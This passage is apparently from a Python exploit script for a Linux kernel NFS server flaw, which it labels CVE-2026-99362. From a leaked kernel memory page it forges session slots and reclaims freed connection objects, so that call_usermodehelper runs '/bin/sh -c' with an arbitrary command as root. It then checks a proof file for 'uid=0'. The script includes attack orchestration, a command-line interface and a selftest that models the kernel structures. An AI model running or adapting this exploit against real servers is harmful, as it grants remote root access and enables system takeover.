        cumh = KTEXT + CUMH_OFF + slide
        self._chunks = dict(zip(("A", "S", "T"),
                                build_chunks(a, s, t, cmd, sh, cumh,
                                             cA['ses'], cA['xp'],
                                             cA['nx'], cA['pr'])))
        self.addr = dict(A=a, S=s, T=t, sh=sh, cumh=cumh)
        return self._chunks

    # -- trigger + proof -------------------------------------------------
    def read_proof(self):
        """Fresh NFS client: read the proof file, return its contents."""
        n2 = NFS(self.host, self.port)
        try:
            r = n2.call(compound(b"", [
                p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                + opaque(b"rd-" + os.urandom(6).hex().encode()) + p32(0)
                + p32(0) + p32(0)]))
            st, ops = walk(r)
            cl2 = struct.unpack_from(">Q", r, ops[0][2])[0]
            r = n2.call(compound(b"", [create_session(cl2, 1, CACHED, 4)]))
            st, ops = walk(r)
            car2 = r[ops[0][2]:ops[0][2] + 16]
            n2.call(compound(b"", [sequence(car2, 1, 0, 0), p32(58) + p32(0)]))
            r = n2.call(compound(
                b"R", [sequence(car2, 2, 0, 0), p32(OP_PUTROOTFH)]
                + [p32(OP_LOOKUP) + opaque(x) for x in self.export]
                + [p32(OP_GETFH)]), AUTH_UNIX)
            st, ops = walk(r)
            d2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                       if n == OP_GETFH and not s), None)
            if not d2:
                return None
            r = n2.call(compound(b"Q", [sequence(car2, 3, 0, 0),
                                        p32(OP_PUTFH) + opaque(d2),
                                        p32(OP_LOOKUP) + opaque(self.proof),
                                        p32(OP_GETFH)]), AUTH_UNIX)
            st, ops = walk(r)
            f2 = next((r[o + 4:o + 4 + u32(r, o)] for n, s, o in ops
                       if n == OP_GETFH and not s), None)
            if not f2:
                return None
            r = n2.call(compound(b"O", [sequence(car2, 4, 0, 0),
                                        p32(OP_PUTFH) + opaque(f2),
                                        open_with_owner(cl2, b"reader"),
                                        p32(OP_READ)]), AUTH_UNIX)
            st, ops = walk(r)
            sid = next((r[o:o + 16] for n, s, o in ops if n == OP_OPEN and not s),
                       None)
            if not sid:
                return None
            r = n2.call(compound(b"RD", [sequence(car2, 5, 0, 0),
                                         p32(OP_READ) + sid + p64(0) + p32(4096)]),
                        AUTH_UNIX)
            st, ops = walk(r)
            data = b""
            for n, s, o in ops:
                if n == OP_READ and not s:
                    ln = u32(r, o + 4)
                    data = r[o + 8:o + 8 + ln]
            return data
        finally:
            n2.close()

    def trigger(self, socks, settle=1.0):
        """Close the transports that may own conn A; CUMH runs on the server.

        call_xpt_users() walks xprt->xpt_users under xpt_lock: the conn must
        be the transport's *only* user (nx == pr) for the loop to end after
        one callback.  We close the candidate sockets one at a time and probe
        the proof file after each close.
        """
        for i, s in enumerate(socks):
            try:
                s.close()
            except OSError:
                pass
            self.log("[*] closed candidate transport %d/%d" % (i + 1, len(socks)))
            time.sleep(settle)
            data = self.read_proof()
            if data:
                return data
        return None


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def build_cmd(export, proof):
    return ("id>" + b"/".join(export).decode() + "/" + proof.decode()).encode()


def plan_from_blob(blob, base, slide=None, victim_session=None, nslots=NSLOTS):
    """Everything --dry-run needs: triple, addresses and the free/alloc order."""
    conns = scan_conns(blob)
    if not conns:
        raise RuntimeError("no conn-shaped record in the blob")
    trip = find_triple(conns, base=base, victim_session=victim_session)
    if not trip:
        raise RuntimeError("no A/A+0x40/A+0x80 triple among %d conns" % len(conns))
    if slide is None:
        slide = vote_slide(blob)
    a, s, t = trip['A'], trip['S'], trip['T']
    writes = plan_forge_writes(a, s, t, nslots)
    return dict(conns=conns, triple=trip, slide=slide, writes=writes,
                free_order=[(w['name'], w['slot']) for w in
                            sorted(writes, key=lambda w: w['slot'])],
                alloc_order=open_order(writes), base=base)


def main(argv=None):
    ap = argparse.ArgumentParser(
        description="CVE-2026-99362 post-leak chain (nfsd4 conn -> "
                    "call_usermodehelper)")
    ap.add_argument("--selftest", action="store_true",
                    help="offline unit checks (no network)")
    ap.add_argument("--blob", help="leaked page blob (3840 bytes)")
    ap.add_argument("--base", help="absolute address of blob[0] (hex)")
    ap.add_argument("--slide", help="KASLR slide (hex, optional)")
    ap.add_argument("--victim", help="victim session id (32 hex chars)")
    ap.add_argument("--victim-session", help="victim session struct address "
                    "(hex, optional: rejects triples owned by it)")
    ap.add_argument("--host", help="NFS server")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--export", default="/".join(x.decode() for x in DEFAULT_EXPORT))
    ap.add_argument("--proof", default=DEFAULT_PROOF.decode())
    ap.add_argument("--cmd", help="command to run as root (default: id > proof)")
    ap.add_argument("--rounds", type=int, default=4)
    ap.add_argument("--per-round", type=int, default=13)
    ap.add_argument("--segs", type=int, default=84, help="slots per session")
    ap.add_argument("--learn-slots", action="store_true",
                    help="locate the forged slots by replay instead of "
                         "assuming slot index == memory order")
    ap.add_argument("--index-seqid", type=int, default=1,
                    help="seqid the victim slots currently hold (learn-slots)")
    ap.add_argument("--trigger-fd", default="",
                    help="comma-separated inherited fds to close as trigger")
    ap.add_argument("--settle", type=float, default=1.0)
    ap.add_argument("--no-grace", action="store_true")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args(argv)

    if args.selftest:
        return selftest()

    if not args.blob:
        ap.error("--blob is required (or use --selftest)")

    export = tuple(x.encode() for x in args.export.split("/"))
    cmd = args.cmd.encode() if args.cmd else build_cmd(export, args.proof.encode())

    with open(args.blob, "rb") as fh:
        blob = fh.read()
    base = int(args.base, 0) if args.base else None
    if base is None:
        base = vote_conn_base(scan_conns(blob))
    if base is None:
        print("[!] cannot determine the conn base from the blob (pass --base)")
        return 1
    slide = int(args.slide, 0) if args.slide else None
    vsess = int(args.victim_session, 0) if args.victim_session else None
    try:
        plan = plan_from_blob(blob, base, slide, vsess, args.segs)
    except RuntimeError as exc:
        print("[!] %s" % exc)
        return 1

    trip = plan['triple']
    print("[*] conns=%d base=%#x A=%#x S=%#x T=%#x slide=%s"
          % (len(plan['conns']), base, trip['A'], trip['S'], trip['T'],
             hex(plan['slide']) if plan['slide'] is not None else None))
    for w in trip['warnings']:
        print("[!] %s" % w)
    for w in plan['writes']:
        print("[*] write: tag=SEQUENCE(slot=%d) -> forges slot %d, principal=%#x (%s)"
              % (w['j0'], w['slot'], w['addr'], w['name']))
    print("[*] kfree order: %s" % " -> ".join(
        "%s@slot%d" % (n, i) for (n, i) in plan['free_order']))
    print("[*] OPEN order: %s" % ", ".join(n for _a, n in plan['alloc_order']))
    if plan['slide'] is None:
        print("[!] no KASLR slide in this blob: pass --slide")
        return 1
    if args.dry_run:
        print("[*] dry run: not touching the network")
        return 0
    if not args.host or not args.victim:
        ap.error("--host and --victim are required to attack")
    return attack(args, plan, cmd, export)


def attack(args, plan, cmd, export):
    victim = bytes.fromhex(args.victim.replace(":", ""))
    if len(victim) != 16:
        print("[!] --victim must be 16 bytes (32 hex chars)")
        return 1
    fc = FreeChain(args.host, args.port, export, args.proof.encode())
    try:
        fc.bootstrap()
        if not args.no_grace and not fc.wait_grace():
            print("[!] grace period did not end")
            return 1
        trip = plan['triple']
        fc.arm(trip['A'], trip['S'], trip['T'], trip['cA'], cmd, plan['slide'])
        writes = plan['writes']
        order = plan['alloc_order']
        if args.learn_slots:
            # locator mode: distinct datalens make each forged slot findable
            dl = [LEAK_WINDOW - 0x40 * k for k in (0, 1, 2)]
            writes = plan_forge_writes(trip['A'], trip['S'], trip['T'],
                                       args.segs, datalens=dl)
            writes.sort(key=lambda w: -w['j0'])
            fc.forge(victim, writes)
            found = fc.identify(victim, dl, args.index_seqid, args.segs)
            fc.log("[*] learned slot indices: %r" % found)
            if len(found) == 3:
                for w in writes:
                    w['slot'] = found[w['datalen']]
                order = open_order(writes)
                fc.log("[*] adapted free order: %s" %
                       ", ".join("%s@%d" % (n, i) for n, i in
                                 [(w['name'], w['slot']) for w in
                                  sorted(writes, key=lambda w: w['slot'])]))
            else:
                fc.log("[!] could not resolve all three slots; falling back "
                       "to the assumed linear index order")
        else:
            # 1. plant the three principals (T lowest index -> freed first)
            fc.forge(victim, writes)
        # 2. one COMPOUND: DESTROY (frees T,S,A) then OPENs (reclaim A,S,T)
        fc.spray_and_destroy(victim, order,
                             rounds=args.rounds, per_round=args.per_round)
        # 3. close the transport whose xpt_users holds A
        socks = []
        for fd in [x for x in args.trigger_fd.split(",") if x]:
            socks.append(socket.socket(fileno=int(fd, 0)))
        if not socks:
            socks = [fc.ctl.s]
        data = fc.trigger(socks, settle=args.settle)
        if data is None:
            print("[!] no proof after closing %d transport(s)" % len(socks))
            return 1
        print("[*] proof: %s" % data.decode(errors="replace").strip())
        return 0 if b"uid=0" in data else 1
    finally:
        fc.ctl.close()


# ---------------------------------------------------------------------------
# Selftest (pure: no sockets, no filesystem writes)
# ---------------------------------------------------------------------------
def _fake_blob(base, nconns=3, ses=0xffff888100001000, xp=None):
    """Synthetic conn page: three adjacent conns, A's list is a singleton."""
    blob = bytearray(0x200)
    if xp is None:
        xp = base - XPT_USERS_OFF + CN_XPT_USER      # xp + 0x1e0 == base + 0x18
    for i in range(nconns):
        o = i * CN_SIZE
        put64(blob, o, base + o)                        # cn_persession.next
        put64(blob, o + 8, base + o)                    # cn_persession.prev
        put64(blob, o + CN_XPT_USER_NEXT, xp + 0x40 * i + XPT_USERS_OFF)
        put64(blob, o + CN_XPT_USER_PREV, xp + 0x40 * i + XPT_USERS_OFF)
        put64(blob, o + CN_XPRT, xp + 0x40 * i)
        put64(blob, o + CN_SESSION, ses + 0x200 * i)
        put64(blob, o + CN_XPT_USER_CB, 0xffffffffc0001234)
        blob[o + CN_FLAGS] = 0
    return bytes(blob)


def selftest():
    fails, checks = [], 0

    def ck(cond, what):
        nonlocal checks
        checks += 1
        if not cond:
            fails.append(what)
            print("  FAIL  %s" % what)
        else:
            print("  ok    %s" % what)

    print("[selftest] struct offsets")
    ck(CN_PERSESSION == 0x00 and CN_XPRT == 0x10, "nfsd4_conn: cn_persession 0x00, cn_xprt 0x10")
    ck(CN_XPT_USER == 0x18 and CN_XPT_USER_NEXT == 0x18, "cn_xpt_user.list at 0x18")
    ck(CN_XPT_USER_PREV - CN_XPT_USER == 0x08, "list.prev at 0x20")
    ck(CN_XPT_USER_CB == 0x28, "cn_xpt_user.callback at 0x28")
    ck(CN_SESSION == 0x30 and CN_FLAGS == 0x38 and CN_SIZE == 0x40,
       "cn_session 0x30, cn_flags 0x38, sizeof 0x40")
    ck(CN_XPT_USER + SVCPT_USER_SIZE <= CN_SIZE, "svc_xpt_user fits in the conn")
    ck(WORK_SIZE == 0x20 and WORK_FUNC == 0x18, "work_struct is 0x20 bytes")
    ck((SI_WORK, SI_COMPLETE, SI_PATH, SI_ARGV, SI_ENVP) ==
       (0x00, 0x20, 0x28, 0x30, 0x38), "subprocess_info head offsets")
    ck((SI_WAIT, SI_RETVAL, SI_INIT, SI_CLEANUP, SI_DATA, SI_SIZE) ==
       (0x40, 0x44, 0x48, 0x50, 0x58, 0x60), "subprocess_info tail offsets")
    ck(CN_XPT_USER + SI_PATH == CN_SIZE == 0x40, "sub_info->path lands in chunk S")
    ck(CN_XPT_USER + SI_ARGV == CN_SIZE + 0x08, "sub_info->argv = S+8")
    ck(CN_XPT_USER + SI_ENVP == CN_SIZE + 0x10, "sub_info->envp = S+0x10")
    ck(CN_XPT_USER + SI_WAIT == CN_SIZE + 0x18, "sub_info->wait = S+0x18")
    ck(CN_XPT_USER + SI_INIT == CN_SIZE + 0x20, "sub_info->init = S+0x20")
    ck(CN_XPT_USER + SI_CLEANUP == CN_SIZE + 0x28, "sub_info->cleanup = S+0x28")
    ck(CN_XPT_USER + SI_DATA == CN_SIZE + 0x30, "sub_info->data = S+0x30")
    ck(CN_XPT_USER + SI_SIZE == 0x78 <= 0x80, "subprocess_info ends inside A/S")
    ck((CR_GROUP_INFO, CR_RAW_PRINCIPAL, CR_PRINCIPAL, CR_TARG_PRINC,
        CR_GSS_MECH, SVC_CRED_SIZE) == (0x08, 0x18, 0x20, 0x28, 0x30, 0x38),
       "svc_cred: group_info 0x08, principals 0x18/0x20/0x28/0x30, 0x38 bytes")
    ck(TAG_CRED == 1 and TAG_DATALEN == 57 and TAG_OPCNT == 61 and TAG_FLAGS == 63,
       "OOB payload maps tag[1]->cred, tag[57/61/63]->slot tail")
    ck(SL_CRED_OFF + SVC_CRED_SIZE == SL_DATALEN_OFF, "slot: cred then sl_datalen")
    ck(SLOT_SIZE == 72 and SLOT_PER_PAGE == 42,
       "slot object 72B -> kmalloc-96, 42 per 4 KiB page")
    ck(NSLOTS % SLOT_PER_PAGE == 0 and NSLOTS // SLOT_PER_PAGE == 2,
       "84 slots fill exactly two pages")
    ck(SL_DATALEN_OFF + 4 == SL_OPCNT_OFF and SL_OPCNT_OFF + 2 == SL_FLAGS_OFF,
       "slot: sl_datalen/sl_opcnt/sl_flags are packed")

    print("[selftest] chunk builders")
    a, s, t = 0xffff888100abc000, 0xffff888100abc040, 0xffff888100abc080
    sh, cumh, ses, xp = 0xffffffffb20753d1, 0xffffffffb209cdc0, 0xffff888100001000, 0xffff888100002000
    nx = pr = xp + XPT_USERS_OFF
    cmd = b"id>/srv/nfs/shared/r"
    ca, cs, ct = build_chunks(a, s, t, cmd, sh, cumh, ses, xp, nx, pr)
    ck(len(ca) == len(cs) == len(ct) == CN_SIZE == 64, "all chunks are 64 bytes")
    ck(q64(ca, CN_PERSESSION) == ses + SE_CONNS_OFF == q64(ca, CN_PERSESSION_PREV),
       "layout_A self-links cn_persession to se_conns")
    ck(q64(ca, CN_XPRT) == xp and q64(ca, CN_SESSION) == 0, "layout_A cn_xprt/cn_session")
    ck(q64(ca, CN_XPT_USER_NEXT) == nx and q64(ca, CN_XPT_USER_PREV) == pr,
       "layout_A keeps the real xpt_users neighbours")
    ck(q64(ca, CN_XPT_USER_CB) == cumh, "layout_A callback = CUMH")
    ck(q64(ca, CN_FLAGS) == 0, "layout_A cn_flags sane (== sub_info->complete NULL)")
    ck(q64(cs, 0x00) == sh and q64(cs, 0x08) == t, "layout_S path/argv")
    ck(q64(cs, 0x38) == s + 0x38, "layout_S tail stamp area")
    ck(q64(ct, 0x00) == sh and q64(ct, 0x08) == t + 0x20 and q64(ct, 0x10) == t + 0x23,
       "layout_T argv array")
    ck(ct[0x20:0x23] == b"-c\x00" and ct[0x23:0x23 + len(cmd)] == cmd,
       "layout_T '-c' + command")
    ck(ct[0x23 + len(cmd)] == 0, "layout_T command is NUL terminated")
    try:
        layout_T(t, sh, b"x" * 22)
        ck(False, "layout_T rejects an oversized command")
    except ValueError:
        ck(True, "layout_T rejects an oversized command")

    print("[selftest] usermode-helper model")
    info = simulate_umh((ca, cs, ct), a, s, t, sh)
    ck(info['callback'] == cumh, "call_xpt_users() runs CUMH for chunk A")
    ck(info['next'] == nx and info['prev'] == pr, "list_del_init() sees real links")
    ck(info['path'] == sh and info['path_str'] == b"/bin/sh", "path = /bin/sh")
    ck(info['argv'] == t, "argv points at chunk T")
    ck(info['argv_str'] == [b"/bin/sh", b"-c", cmd], "argv = [/bin/sh, -c, cmd]")
    ck(info['argv_terminated'], "argv array is NULL terminated")
    ck(info['envp'] == 0, "envp = NULL")
    ck(info['wait'] == 0, "wait = UMH_NO_WAIT (no complete/cleanup/kfree)")
    ck(info['complete'] == 0 and info['init'] == 0 and info['cleanup'] == 0
       and info['data'] == 0, "complete/init/cleanup/data all NULL")

    print("[selftest] free-path cred forge")
    tag = forge_cred_tag(a)
    ck(len(tag) == 64, "tag is 64 bytes")
    ck(q64(tag, TAG_CRED + CR_GROUP_INFO) == 0, "cr_group_info == 0 (free path rule)")
    ck(q64(tag, TAG_CRED + CR_PRINCIPAL) == a, "cr_principal = target address")
    ck(q64(tag, TAG_CRED + CR_RAW_PRINCIPAL) == 0
       and q64(tag, TAG_CRED + CR_TARG_PRINC) == 0
       and q64(tag, TAG_CRED + CR_GSS_MECH) == 0,
       "raw_principal/targ_princ/gss_mech == 0")
    ck(d32(tag, TAG_CRED + CR_UID) == 0 and d32(tag, TAG_CRED + CR_GID) == 0,
       "uid/gid == 0")
    ck(d32(tag, TAG_DATALEN) == 0 and tag[TAG_FLAGS] & NFSD4_SLOT_INUSE == 0,
       "sl_datalen 0 and slot not INUSE (replayable, inert)")
    ck(tag[64 - 1 - 1] == 0, "no stray bytes past sl_flags")
    loc = forge_cred_tag(a, 3840)
    ck(d32(loc, TAG_DATALEN) == 3840 and q64(loc, TAG_CRED + CR_PRINCIPAL) == a
       and q64(loc, TAG_CRED + CR_GROUP_INFO) == 0,
       "locator tag: big sl_datalen, same principal, group_info still 0")
    wl = plan_forge_writes(a, s, t, NSLOTS, datalens=(3840, 3776, 3712))
    ck(sorted(wd['datalen'] for wd in wl) == [3712, 3776, 3840]
       and all(d32(wd['tag'], TAG_DATALEN) == wd['datalen'] for wd in wl),
       "locator writes carry distinct sl_datalen values")
    ck([w['j0'] for w in wl] == sorted([w['j0'] for w in wl], reverse=True),
       "locator writes are still sent with decreasing j0")

    print("[selftest] free order / LIFO")
    writes = plan_forge_writes(a, s, t, NSLOTS)
    ck([w['name'] for w in writes] == ["A", "S", "T"],
       "writes are emitted A, S, T (decreasing j0)")
    ck([w['j0'] for w in writes] == sorted([w['j0'] for w in writes], reverse=True),
       "j0 strictly decreasing")
    ck(all(w['slot'] == w['j0'] + 1 for w in writes), "tag written at j0 lands on j0+1")
    idx = {w['name']: w['slot'] for w in writes}
    ck(idx['T'] < idx['S'] < idx['A'], "T lowest index, S middle, A highest")
    ck(idx['A'] == NSLOTS - 1, "A is the very last slot freed")
    order = open_order(writes)
    ck(order == [(a, 'A'), (s, 'S'), (t, 'T')], "LIFO: OPEN order is A, S, T")
    # a different (learned) index assignment must still come out right
    other = open_order([dict(addr=a, slot=41, name='A'),
                        dict(addr=s, slot=7, name='S'),
                        dict(addr=t, slot=63, name='T')])
    ck(other == [(t, 'T'), (a, 'A'), (s, 'S')], "open_order adapts to learned indices")

    print("[selftest] blob scan / triple")
    base = 0xffff888100abc000
    blob = _fake_blob(base)
    conns = scan_conns(blob)
    ck(len(conns) == 3, "3 conns found in the synthetic blob")
    ck(vote_conn_base(conns) == base, "vote_conn_base recovers the base address")
    trip = find_triple(conns, base)
    ck(trip['A'] == base and trip['S'] == base + 0x40 and trip['T'] == base + 0x80,
       "find_triple returns A/A+0x40/A+0x80")
    ck(trip['singleton'], "singleton xpt_users detected (nx == pr)")
    ck(trip['warnings'] == [], "no warnings for a clean triple")
    owned = find_triple(conns, base, victim_session=conns[0]['ses'])
    ck(owned['owned'], "triple owned by the victim session is flagged")
    ck(any("double free" in w for w in owned['warnings']),
       "double-free warning is emitted")
    ck(vote_slide(b"\x00" * 64) is None, "vote_slide returns None on an empty blob")

    print("[selftest] plan/dry-run plumbing")
    p = plan_from_blob(blob, base, slide=0x3b000000)
    ck(p['triple']['A'] == base and p['writes'][0]['name'] == 'A',
       "plan_from_blob produces the same triple")
    ck(p['alloc_order'] == [(base, 'A'), (base + 0x40, 'S'), (base + 0x80, 'T')],
       "plan allocation order A, S, T")
    ch = build_chunks(base, base + 0x40, base + 0x80, b"id", sh, cumh, ses, xp, nx, pr)
    got = simulate_umh(ch, base, base + 0x40, base + 0x80, sh)
    ck(got['argv_str'] == [b"/bin/sh", b"-c", b"id"], "short command round-trips")
    ck(FreeChain._stamp(ch[0], 7, "A") != FreeChain._stamp(ch[1], 7, "S"),
       "owner stamps make names unique")
    ck(FreeChain._stamp(ch[2], 7, "T")[0x38] == 0,
       "stamp keeps the command NUL intact")

    print("[selftest] %d checks, %d failure(s)" % (checks, len(fails)))
    return 0 if not fails else 1


if __name__ == "__main__":
    sys.exit(main())
